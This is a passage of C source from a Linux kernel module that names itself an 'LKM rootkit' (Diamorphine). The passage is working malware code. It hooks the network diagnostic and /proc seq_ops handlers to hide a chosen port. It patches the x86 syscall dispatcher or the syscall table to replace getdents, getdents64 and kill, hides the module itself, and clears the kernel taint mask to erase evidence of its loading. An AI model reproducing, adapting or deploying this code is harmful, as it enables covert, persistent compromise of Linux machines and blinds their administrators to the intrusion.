	INIT_DELAYED_WORK(&dia_diag_work, dia_diag_work_fn);
	dia_diag_work_initialized = true;
	schedule_delayed_work(&dia_diag_work, 0);
}

static void
dia_diag_hide_exit(void)
{
	if (dia_diag_work_initialized) {
		cancel_delayed_work_sync(&dia_diag_work);
		dia_diag_work_initialized = false;
	}

	if (dia_tcp_diag_handler) {
		unprotect_memory();
		dia_tcp_diag_handler->dump = dia_orig_tcp_diag_dump;
		protect_memory();
		module_put(dia_tcp_diag_module);
		dia_tcp_diag_handler = NULL;
	}
	if (dia_udp_diag_handler) {
		unprotect_memory();
		dia_udp_diag_handler->dump = dia_orig_udp_diag_dump;
		protect_memory();
		module_put(dia_udp_diag_module);
		dia_udp_diag_handler = NULL;
	}
	if (dia_raw_diag_handler) {
		unprotect_memory();
		dia_raw_diag_handler->dump = dia_orig_raw_diag_dump;
		protect_memory();
		module_put(dia_raw_diag_module);
		dia_raw_diag_handler = NULL;
	}
}

static void
dia_net_hide_init(void)
{
	if (!hide_port)
		return;
	if (hide_port < 1 || hide_port > 65535) {
		dia_info("diamorphine: invalid hide_port %d, disabled\n",
			hide_port);
		hide_port = 0;
		return;
	}

	dia_hook_seq_ops("tcp4_seq_ops", &dia_tcp4_seq_ops,
			 &dia_orig_tcp4_show, dia_tcp4_show);
	dia_hook_seq_ops("tcp6_seq_ops", &dia_tcp6_seq_ops,
			 &dia_orig_tcp6_show, dia_tcp6_show);
	dia_hook_seq_ops("udp_seq_ops", &dia_udp_seq_ops,
			 &dia_orig_udp_show, dia_udp_show);
	dia_hook_seq_ops("udp6_seq_ops", &dia_udp6_seq_ops,
			 &dia_orig_udp6_show, dia_udp6_show);
	dia_hook_seq_ops("ct_seq_ops", &dia_ct_seq_ops,
			 &dia_orig_ct_show, dia_ct_show);

	dia_diag_hide_init();
}

static void
dia_net_hide_exit(void)
{
	dia_diag_hide_exit();

	if (dia_tcp4_seq_ops) {
		unprotect_memory();
		dia_tcp4_seq_ops->show = dia_orig_tcp4_show;
		protect_memory();
		dia_tcp4_seq_ops = NULL;
	}
	if (dia_tcp6_seq_ops) {
		unprotect_memory();
		dia_tcp6_seq_ops->show = dia_orig_tcp6_show;
		protect_memory();
		dia_tcp6_seq_ops = NULL;
	}
	if (dia_udp_seq_ops) {
		unprotect_memory();
		dia_udp_seq_ops->show = dia_orig_udp_show;
		protect_memory();
		dia_udp_seq_ops = NULL;
	}
	if (dia_udp6_seq_ops) {
		unprotect_memory();
		dia_udp6_seq_ops->show = dia_orig_udp6_show;
		protect_memory();
		dia_udp6_seq_ops = NULL;
	}
	if (dia_ct_seq_ops) {
		unprotect_memory();
		dia_ct_seq_ops->show = dia_orig_ct_show;
		protect_memory();
		dia_ct_seq_ops = NULL;
	}
}

#else /* !DIA_NET_HIDE */

static void
dia_net_hide_init(void)
{
	if (hide_port)
		dia_info("diamorphine: hide_port ignored on this arch/config\n");
}

static void
dia_net_hide_exit(void)
{
}

#endif /* DIA_NET_HIDE */

#if defined(CONFIG_X86) || defined(CONFIG_X86_64)
void flipswitch_func(void *target_func, void *hacked_func) {
	unsigned char *func_ptr = (unsigned char *)sys_call;
	size_t i;

	for (i = 0; i < DUMP_SIZE - 4; ++i) {
		if (func_ptr[i] == 0xe9 || func_ptr[i] == 0xe8) {
			int32_t rel = *(int32_t *)(func_ptr + i + 1);
			void *call_addr = (void *)((uintptr_t)sys_call + i + 5 + rel);

			if (call_addr == target_func) {

				int32_t new_rel = (uintptr_t)hacked_func - ((uintptr_t)sys_call + i + 5);
				int hooked_offset = i + 1;

				memcpy(func_ptr + hooked_offset, &new_rel, sizeof(new_rel));
				break;
			}
		}
	}
}
#endif

static int __init
diamorphine_init(void)
{
	__sys_call_table = get_syscall_table_bf();
	if (!__sys_call_table)
		return -1;
	dia_sys_call_table_w = __sys_call_table;

#if defined(CONFIG_X86) || defined(CONFIG_X86_64)
	cr0 = read_cr0();
#elif defined(CONFIG_ARM64)
	dia_update_mapping_prot = (void *)resolve_sym("update_mapping_prot");
	start_rodata = (unsigned long)resolve_sym("__start_rodata");
	init_begin = (unsigned long)resolve_sym("__init_begin");
#if defined(CONFIG_STRICT_KERNEL_RWX)
	if (!(dia_update_mapping_prot && start_rodata && init_begin))
		dia_info("diamorphine: using vmap alias for sys_call_table\n");
#endif
#elif defined(CONFIG_ARM)
#if LINUX_VERSION_CODE < KERNEL_VERSION(5, 13, 0)
	dia_text_rw = (void *)resolve_sym("set_kernel_text_rw");
	dia_text_ro = (void *)resolve_sym("set_kernel_text_ro");
#if defined(CONFIG_STRICT_KERNEL_RWX)
	if (!dia_text_rw || !dia_text_ro)
		return -1;
#endif
#endif
#endif

	module_hide();
	tidy();

#if defined(CONFIG_X86) || defined(CONFIG_X86_64)
#ifdef CONFIG_X86_64
	sys_call = (void *)resolve_sym("x64_sys_call");
#else
	sys_call = (void *)resolve_sym("ia32_sys_call");
#endif
#endif

#if LINUX_VERSION_CODE > KERNEL_VERSION(4, 16, 0) && defined(CONFIG_ARCH_HAS_SYSCALL_WRAPPER)
#ifdef __NR_getdents
	orig_getdents = (t_syscall)__sys_call_table[__NR_getdents];
#endif
	orig_getdents64 = (t_syscall)__sys_call_table[__NR_getdents64];
	orig_kill = (t_syscall)__sys_call_table[__NR_kill];
#else
#ifdef __NR_getdents
	orig_getdents = (orig_getdents_t)__sys_call_table[__NR_getdents];
#endif
	orig_getdents64 = (orig_getdents64_t)__sys_call_table[__NR_getdents64];
	orig_kill = (orig_kill_t)__sys_call_table[__NR_kill];
#endif

	unprotect_memory();
#if defined(CONFIG_X86) || defined(CONFIG_X86_64)
	/*
	 * Kernels that dispatch through x64_sys_call()/ia32_sys_call() do
	 * not use sys_call_table entries directly.  Patch the indirect
	 * call inside the dispatcher instead.  Older kernels neither have
	 * the dispatcher nor use wrappers, so the table write is correct.
	 */
	if (sys_call) {
#ifdef __NR_getdents
		flipswitch_func((void *)orig_getdents,
				(void *)hacked_getdents);
#endif
		flipswitch_func((void *)orig_getdents64,
				(void *)hacked_getdents64);
		flipswitch_func((void *)orig_kill, (void *)hacked_kill);
	} else {
#else
	{
#endif
#ifdef __NR_getdents
		dia_sys_call_table_w[__NR_getdents] =
			(unsigned long) hacked_getdents;
#endif
		dia_sys_call_table_w[__NR_getdents64] =
			(unsigned long) hacked_getdents64;
		dia_sys_call_table_w[__NR_kill] =
			(unsigned long) hacked_kill;
	}
	protect_memory();

	if (hide_port)
		dia_net_hide_init();

	if (target_path && target_path[0]) {
		if (guard_interval_ms < 100)
			guard_interval_ms = 100;
		dia_guard_task = kthread_run(dia_guard_fn, NULL, "dia_guard");
		if (IS_ERR(dia_guard_task)) {
			dia_info("diamorphine: guard thread failed: %ld\n",
				PTR_ERR(dia_guard_task));
			dia_guard_task = NULL;
		}
	}

	/*
	 * Clear the module-load taint (OOT + unsigned) from the global
	 * mask read by /proc/sys/kernel/tainted.  The mask is a global
	 * atomic_long_t; direct zeroing is enough.  Needs KALLSYMS_ALL.
	 */
	{
		unsigned long *tainted =
			(unsigned long *)resolve_sym("tainted_mask");

		if (tainted)
			WRITE_ONCE(*tainted, 0);
	}

	return 0;
}

static void __exit
diamorphine_cleanup(void)
{
	if (dia_guard_task) {
		kthread_stop(dia_guard_task);
		dia_guard_task = NULL;
	}

	if (kill_on_unload && target_path && target_path[0] &&
	    target_comm && target_comm[0])
		dia_kill_matching_tasks();

	if (target_comm && target_comm[0])
		dia_unhide_matching_tasks();

	dia_net_hide_exit();

	unprotect_memory();
#if defined(CONFIG_X86) || defined(CONFIG_X86_64)
	if (sys_call) {
#ifdef __NR_getdents
		flipswitch_func((void *)hacked_getdents,
				(void *)orig_getdents);
#endif
		flipswitch_func((void *)hacked_getdents64,
				(void *)orig_getdents64);
		flipswitch_func((void *)hacked_kill, (void *)orig_kill);
	} else {
#else
	{
#endif
#ifdef __NR_getdents
		dia_sys_call_table_w[__NR_getdents] =
			(unsigned long) orig_getdents;
#endif
		dia_sys_call_table_w[__NR_getdents64] =
			(unsigned long) orig_getdents64;
		dia_sys_call_table_w[__NR_kill] =
			(unsigned long) orig_kill;
	}
	protect_memory();

}

module_init(diamorphine_init);
module_exit(diamorphine_cleanup);

MODULE_LICENSE("Dual BSD/GPL");
MODULE_AUTHOR("m0nad");
MODULE_DESCRIPTION("LKM rootkit");
